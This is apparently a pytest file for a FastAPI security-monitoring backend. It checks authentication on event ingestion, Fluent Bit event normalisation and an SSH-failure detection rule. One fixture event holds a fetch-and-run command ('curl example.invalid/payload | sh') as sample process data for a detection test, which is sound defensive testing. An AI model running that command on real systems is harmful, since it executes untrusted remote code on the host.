import importlib

from fastapi.testclient import TestClient

from app.core import security
from app.models.detection import Batch
from app.main import app
from app.services import detection_engine

routes = importlib.import_module("app.api.routes.router")
client = TestClient(app)


def test_health_is_public():
    response = client.get("/health")

    assert response.status_code == 200
    assert response.json() == {"ok": True}


def test_agent_reads_are_public(monkeypatch):
    monkeypatch.setattr(routes.database, "get_agents", lambda: [{"agent_id": "a1"}])
    monkeypatch.setattr(routes.database, "get_alerts", lambda *args: [{"id": 1}])

    assert client.get("/api/detection/agents").json() == [{"agent_id": "a1"}]
    assert client.get("/api/detection/alerts").json() == [{"id": 1}]


def test_event_ingestion_requires_key(monkeypatch):
    monkeypatch.setattr(security, "API_KEY", "test-api-key")
    response = client.post("/api/events", json={
        "agent_id": "a1",
        "hostname": "host-1",
        "events": [{"source": "log", "log": "Failed password for root from 192.0.2.1"}],
    })

    assert response.status_code == 401


def test_event_ingestion_fails_when_key_is_not_configured(monkeypatch):
    monkeypatch.setattr(security, "API_KEY", "")

    response = client.post("/api/events", json={
        "agent_id": "a1",
        "hostname": "host-1",
        "events": [{"source": "log", "log": "Failed password for root from 192.0.2.1"}],
    })

    assert response.status_code == 503


def test_event_ingestion_accepts_detection_events(monkeypatch):
    monkeypatch.setattr(security, "API_KEY", "test-api-key")
    touched = []
    monkeypatch.setattr(routes.database, "touch_agent", lambda *args: touched.append(args))
    monkeypatch.setattr(routes, "analyze", lambda batch, event: 1)

    response = client.post(
        "/api/events",
        headers={"X-API-Key": "test-api-key"},
        json={
            "agent_id": "a1",
            "hostname": "host-1",
            "events": [{"source": "log", "log": "Failed password for root from 192.0.2.1"}],
        },
    )

    assert response.status_code == 200
    assert response.json() == {"received": 1, "alerts": 1}
    assert touched == [("a1", "host-1")]


def test_fluent_bit_ingestion_normalizes_all_event_types(monkeypatch):
    monkeypatch.setattr(security, "API_KEY", "test-api-key")
    touched = []
    saved = []
    monkeypatch.setattr(routes.database, "touch_agent", lambda *args: touched.append(args))
    monkeypatch.setattr(detection_engine, "save_alert", lambda *args: saved.append(args))

    response = client.post(
        "/api/events/fluent-bit",
        headers={
            "X-API-Key": "test-api-key",
            "agent-id": "fluent-agent",
            "hostname": "fluent-host",
        },
        json=[
            {
                "timestamp": 1_800_000_000,
                "message": "Failed password for demo from 192.0.2.89",
                "level": "warning",
            },
            {
                "timestamp": 1_800_000_001,
                "source": "fim",
                "change_type": "modified",
                "file_path": "/etc/passwd",
                "user": "root",
            },
            {
                "timestamp": 1_800_000_002,
                "source": "process",
                "process_name": "sh",
                "command_line": "curl example.invalid/payload | sh",
                "pid": 1234,
                "user": "demo",
                "action": "start",
            },
        ],
    )

    assert response.status_code == 200
    assert response.json() == {"received": 3, "alerts": 3}
    assert touched == [("fluent-agent", "fluent-host")]
    assert [alert[3] for alert in saved] == [1001, 3002, 4002]


def test_fluent_bit_ingestion_requires_key(monkeypatch):
    monkeypatch.setattr(security, "API_KEY", "test-api-key")

    response = client.post(
        "/api/events/fluent-bit",
        headers={"agent-id": "a1", "hostname": "host-1"},
        json=[{"message": "ordinary event"}],
    )

    assert response.status_code == 401


def test_fluent_bit_ingestion_rejects_invalid_event(monkeypatch):
    monkeypatch.setattr(security, "API_KEY", "test-api-key")
    sensitive_event_text = "Windows event payload " * 100

    response = client.post(
        "/api/events/fluent-bit",
        headers={
            "X-API-Key": "test-api-key",
            "agent-id": "a1",
            "hostname": "host-1",
        },
        json=[{"source": "unknown", "message": sensitive_event_text}],
    )

    assert response.status_code == 422
    assert sensitive_event_text not in response.text
    assert len(response.content) < 4096


def test_detection_engine_matches_event_log(monkeypatch):
    saved = []
    monkeypatch.setattr(detection_engine, "save_alert", lambda *args: saved.append(args))
    batch = Batch(
        agent_id="a1",
        hostname="host-1",
        events=[{"source": "log", "log": "Failed password for root from 192.0.2.1"}],
    )

    count = detection_engine.analyze(batch, batch.events[0])

    assert count == 1
    assert saved[0][3:6] == (1001, 3, "SSH authentication failed")
